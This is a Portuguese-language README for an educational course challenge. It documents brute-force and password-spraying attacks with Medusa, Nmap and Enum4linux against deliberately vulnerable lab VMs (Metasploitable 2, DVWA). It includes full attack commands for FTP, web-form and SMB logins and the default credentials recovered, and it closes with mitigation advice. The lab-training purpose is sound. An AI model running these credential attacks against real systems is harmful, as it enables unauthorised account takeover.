# 🔐 Desafio DIO: Ataques de Força Bruta com Kali Linux e Medusa

## 📋 Sobre o Projeto

Este repositório documenta a execução prática do desafio proposto pela **DIO (Digital Innovation One)**, focado na compreensão, simulação e mitigação de ataques de força bruta (*Brute Force*) e pulverização de senhas (*Password Spraying*).

Os testes foram realizados exclusivamente em **ambiente controlado e isolado**, utilizando máquinas virtuais vulneráveis propositalmente para fins educacionais e de auditoria de segurança.

> ⚠️ **Aviso Legal:** Todas as técnicas e ferramentas apresentadas neste repositório foram utilizadas estritamente em laboratório local isolado. O uso dessas técnicas contra sistemas sem autorização explícita é ilegal.

---

## 🛠️ Tecnologias e Ambiente Utilizado

* **Virtualizador:** Oracle VM VirtualBox
* **Máquina Atacante:** Kali Linux (`192.168.56.101`)
* **Máquina Alvo:** Metasploitable 2 (`192.168.56.102`)
* **Aplicação Web Vulnerável:** DVWA (Damn Vulnerable Web Application)
* **Ferramentas:** `Medusa`, `Nmap`, `Enum4linux`

### Configuração de Rede
Ambas as máquinas virtuais foram configuradas em modo **Host-Only Adapter (Placa em modo exclusivo de hospedeiro)**, garantindo comunicação apenas entre o host e as VMs, sem exposição externa.

---

## 📁 Estrutura do Repositório

```text
├── README.md               # Documentação completa do desafio
├── wordlists/
│   ├── users.txt           # Lista customizada de usuários para testes
│   └── passwords.txt       # Lista customizada de senhas fracas
└── images/                 # Evidências e capturas de tela dos testes
    ├── 01-nmap-recon.png
    ├── 02-medusa-ftp.png
    ├── 03-medusa-dvwa.png
    └── 04-medusa-smb.png
```

---

## 🚀 Passo a Passo da Execução

### 1. Reconhecimento Inicial (Nmap)
Antes de iniciar os ataques, foi realizado o mapeamento de portas e serviços ativos no alvo para identificar vetores de entrada:

```bash
nmap -sV -p 21,80,139,445 192.168.56.102
```
* **Resultado:** Portas `21 (FTP)`, `80 (HTTP)` e `139/445 (SMB)` identificadas como abertas.

---

### 2. Preparação das Wordlists
Criação de dicionários enxutos para otimizar o tempo de execução no laboratório:

```bash
# Criação da lista de usuários
printf "msfadmin\nuser\nservice\nadmin\npostgres\n" > wordlists/users.txt

# Criação da lista de senhas
printf "123456\npassword\nmsfadmin\nadmin\nuser\nservice\n" > wordlists/passwords.txt
```

---

### 3. Cenário A: Força Bruta em FTP
Ataque automatizado contra o serviço `vsftpd` na porta 21 utilizando o módulo `ftp` do Medusa:

```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -t 4
```

* **Credenciais encontradas:** `msfadmin:msfadmin` e `user:user`
* **Validação:** Acesso confirmado via terminal com `ftp 192.168.56.102`.

*(Insira aqui sua evidência: `![Teste FTP](images/02-medusa-ftp.png)`)*

---

### 4. Cenário B: Força Bruta em Formulário Web (DVWA)
Para atacar o formulário de login do **DVWA** (configurado em nível de segurança *Low*), foi necessário capturar o cookie de sessão (`PHPSESSID`) via DevTools do navegador após autenticar na plataforma.

```bash
medusa -h 192.168.56.102 -u admin -P wordlists/passwords.txt -M web-form \
  -m FORM:"/dvwa/vulnerabilities/brute/" \
  -m FORM-DATA:"get?username=&password=&Login=Login" \
  -m DENY-SIGNAL:"Username and/or password incorrect." \
  -m COOKIE:"PHPSESSID=INSIRA_SEU_COOKIE_AQUI; security=low"
```

* **Credencial encontrada:** `admin:password`
* **Validação:** Login realizado com sucesso na interface web do DVWA.

*(Insira aqui sua evidência: `![Teste DVWA](images/03-medusa-dvwa.png)`)*

---

### 5. Cenário C: Enumeração e Password Spraying em SMB
Para evitar o bloqueio de contas (*Account Lockout*), foi aplicada a técnica de **Password Spraying** (testar uma única senha comum contra vários usuários válidos).

1. **Enumeração de usuários válidos via SMB:**
```bash
enum4linux -U 192.168.56.102
```

2. **Execução do Password Spraying com Medusa:**
```bash
medusa -h 192.168.56.102 -U wordlists/users.txt -p msfadmin -M smbnt
```

* **Credencial encontrada:** `msfadmin:msfadmin`

*(Insira aqui sua evidência: `![Teste SMB](images/04-medusa-smb.png)`)*

---

## 🛡️ Recomendações de Mitigação e Defesa

Com base nas vulnerabilidades exploradas, as seguintes contramedidas são recomendadas para proteger ambientes reais:

1. **Política de Senhas Fortes:** Implementar requisitos mínimos de complexidade (mínimo de 12 caracteres, letras maiúsculas/minúsculas, números e símbolos) e bloquear senhas comuns/vazadas.
2. **Bloqueio de Conta e Rate Limiting:** Configurar bloqueio temporário após X tentativas falhas e utilizar ferramentas como **Fail2Ban** para banir IPs suspeitos automaticamente.
3. **Autenticação Multifator (MFA/2FA):** Exigir um segundo fator de autenticação, tornando senhas comprometidas insuficientes para o acesso.
4. **Substituição de Protocolos Inseguros:** Desativar serviços que trafegam credenciais em texto claro (como FTP e Telnet), substituindo-os por **SFTP/FTPS** e **SSH**.
5. **Proteção em Aplicações Web:** Implementar **CAPTCHA** após falhas consecutivas de login e utilizar tokens anti-CSRF adequados.
6. **Monitoramento e Logs:** Centralizar logs de autenticação em um SIEM para alertar sobre picos anômalos de falhas de login (*Event ID 4625* no Windows ou `/var/log/auth.log` no Linux).
